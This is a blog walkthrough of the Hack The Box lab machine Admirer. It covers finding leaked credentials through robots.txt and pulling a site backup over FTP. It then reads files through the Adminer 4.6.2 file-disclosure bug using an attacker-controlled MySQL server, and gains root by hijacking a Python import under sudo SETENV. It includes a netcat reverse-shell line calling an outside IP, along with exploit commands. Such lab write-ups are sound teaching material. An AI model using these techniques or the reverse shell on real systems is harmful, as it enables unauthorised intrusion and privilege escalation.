---
title: "Hackthebox Admirer Walkthrough"
description: "Hackthebox Admirer Walkthrough"
date: 2026-12-30 22:10:00 +0530
categories: [Walkthrough]
tags: [hackthebox,Admirer,Walkthrough,Linux]
image :
    path : /assets/img/admirer/banner.png
---

- Admirer is a Linux Easy Level Machine . we dig some creds out of a hidden `robots.txt` directory , use them to pull a full backup of the website over FTP , find an exposed `Adminer` instance in the source , abuse the Adminer 4.6.2 file-read bug to steal the real database password out of `index.php` , and finally hijack a Python import to turn a `sudo` script into a root shell .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- as always we kick off with an nmap scan .

```
$ nmap -sC -sV -p- 10.129.229.101 --min-rate=5000 -oN admirer.nmap

PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.3
22/tcp open  ssh     OpenSSH 7.4p1 Debian 10+deb9u7
80/tcp open  http    Apache httpd 2.4.25 ((Debian))
|_http-robots.txt: 1 disallowed entry
|_/admin-dir
|_http-title: Admirer
```

- three ports , `21` ftp , `22` ssh and `80` http . the interesting bit is already in the scan output , nmap's `http-robots.txt` script picked up a disallowed entry `/admin-dir` . i add `admirer.htb` to my hosts file and take a look at the site .

![](/assets/img/admirer/20260627172259.png)

![](/assets/img/admirer/20260627172506.png)

- the site itself is just a static image gallery , nothing clickable . so the real lead is that `robots.txt` entry .

```
$ curl http://admirer.htb/robots.txt

User-agent: *
# This folder contains personal contacts and creds, so no one -not even robots- should see it - waldo
Disallow: /admin-dir
```

- someone named `waldo` left a very loud comment , "this folder contains personal contacts and creds" . the directory listing is off , but the file names are guessable . a quick wordlist against `/admin-dir/` turns up `contacts.txt` and `credentials.txt` .

```
http://admirer.htb/admin-dir/contacts.txt
http://admirer.htb/admin-dir/credentials.txt
```

- `contacts.txt` gives me a list of employee names and emails , and `credentials.txt` is the good one , it leaks an internal mail account , an FTP account and a wordpress account .

```
[Internal mail account]
w.cooper@admirer.htb
fgJr6q#S\W:$P

[FTP account]
ftpuser
%n?4Wz}R$tTF7

[Wordpress account]
admin
w0rdpr3ss01!
```

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- the FTP creds are what matter here . i log into the ftp service as `ftpuser` and there are two files sitting there , a database dump and a full tarball of the website .

```
$ ftp 10.129.229.101
Name: ftpuser
230 Login successful.

ftp> ls
-rw-r--r--  1 0  0     3405 Dec 02  2019 dump.sql
-rw-r--r--  1 0  0  5270987 Dec 03  2019 html.tar.gz
ftp> mget *
```

- pulling the `html.tar.gz` backup is the key move , it is a snapshot of the webroot and it contains a whole `utility-scripts/` folder that is not obvious from the outside . inside there is a `db_admin.php` with a mysql password for `waldo` , but that one is dead (it was clearly rotated) . more interesting is `admin_tasks.php` , a little web interface that runs `/opt/scripts/admin_tasks.sh` based on a `task` parameter you control .

![](/assets/img/admirer/20260627175721.png)

![](/assets/img/admirer/20260627175853.png)

![](/assets/img/admirer/20260627180013.png)

![](/assets/img/admirer/20260627180143.png)

- the real win is realising the backup is a point-in-time snapshot , the live server has files the backup doesn't . so i fuzz the live `/utility-scripts/` directory and that turns up an `adminer.php` .

```
$ feroxbuster --url http://admirer.htb/utility-scripts/ -x php,txt --no-recursion

200  GET  http://admirer.htb/utility-scripts/info.php
200  GET  http://admirer.htb/utility-scripts/phptest.php
200  GET  http://admirer.htb/utility-scripts/adminer.php
```

![](/assets/img/admirer/20260627182148.png)

![](/assets/img/admirer/20260627182308.png)

- `Adminer` is a single-file database manager , and this one is version `4.6.2` , which is vulnerable to a file-disclosure bug . the trick is you don't attack the target's database , you point Adminer at a database you control . if i stand up my own MariaDB and log into the target's Adminer using my own server and creds , then any `LOAD DATA LOCAL INFILE` i run reads files off the *target's* filesystem and drops them into my table .

- so on my box i set up a throwaway mysql with a `backup` database and a user allowed to connect from the target , and point the bind-address at my tun0 .

```
ALTER USER 'root'@'localhost' IDENTIFIED BY 'nothing@123';
CREATE DATABASE backup; USE backup; CREATE TABLE backup (name VARCHAR(2000));
CREATE USER 'backup'@'10.129.229.101' IDENTIFIED BY 'nothing@123';
GRANT ALL PRIVILEGES ON backup.* TO 'backup'@'10.129.229.101';
```

![](/assets/img/admirer/20260627213250.png)

- now from the target's Adminer i log into *my* server , and run a `LOAD DATA LOCAL INFILE` . there is an `open_basedir` restriction locked to `/var/www/html` , so i can't read `/etc/passwd` directly , but i can read the live `index.php` (one directory up from `utility-scripts`) , which is exactly the file i want .

```
LOAD DATA LOCAL INFILE '../index.php'
INTO TABLE backup.backup
FIELDS TERMINATED BY "\n"
```

![](/assets/img/admirer/20260627213555.png)

![](/assets/img/admirer/20260627213621.png)

![](/assets/img/admirer/20260627213653.png)

![](/assets/img/admirer/20260627213928.png)

![](/assets/img/admirer/20260627213943.png)

![](/assets/img/admirer/20260627214023.png)

- the file lands in my table and i read it back , and there it is , the real , current database password for `waldo` .

```
$servername = "localhost";
$username = "waldo";
$password = "&<h5b~yK3F#{PaPB&dA}{H>";
```

![](/assets/img/admirer/20260627214032.png)

- that password is reused for waldo's system account , so i just SSH in and grab the user flag .

```
$ ssh waldo@10.129.229.101
waldo@admirer:~$ id
uid=1000(waldo) gid=1000(waldo) groups=1000(waldo),1001(admins)
waldo@admirer:~$ cat user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- first thing i check is `sudo -l` .

```
waldo@admirer:~$ sudo -l

User waldo may run the following commands on admirer:
    (ALL) SETENV: /opt/scripts/admin_tasks.sh
```

- so waldo can run that `admin_tasks.sh` script as root , and crucially with `SETENV` , meaning i'm allowed to pass environment variables through to it . looking at the script , option `6` ("backup web data") calls `/opt/scripts/backup.py` , and that python script does `from shutil import make_archive` .

```
#!/usr/bin/python3
from shutil import make_archive
src = '/var/www/html/'
dst = '/var/backups/html'
make_archive(dst, 'gztar', src)
```

- that `import` is the whole vulnerability . python searches `PYTHONPATH` before the standard library , and `SETENV` lets me hand `PYTHONPATH` to the root process . so i write my own `shutil.py` into a world-writable directory with a malicious `make_archive` , and when the root script imports `shutil` , it imports *mine* .

```
waldo@admirer:~$ cat /dev/shm/shutil.py
import os
def make_archive(a, b, c):
    os.system('nc 10.10.16.93 2334 -e /bin/bash')
```

- then i run the sudo command , passing `PYTHONPATH` directly to sudo (not just exporting it , that is the part that trips people up) and calling task `6` .

```
waldo@admirer:~$ sudo PYTHONPATH=/dev/shm /opt/scripts/admin_tasks.sh 6
Running backup script in the background, it might take a while...
```

- my listener catches the shell as root , and i read the final flag .

```
$ nc -lvnp 2334
root@admirer:/home/waldo# cat /root/root.txt
```

![](/assets/img/admirer/20260627223357.png)

- and that's Admirer owned . it's a really tidy easy box , leaking creds in a "hidden" folder , a backup that is slightly out of date versus the live server , the classic Adminer 4.6.2 file-read , and a python library-hijack for root . the Adminer trick (pointing it at your own db to read remote files) is the one worth remembering .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
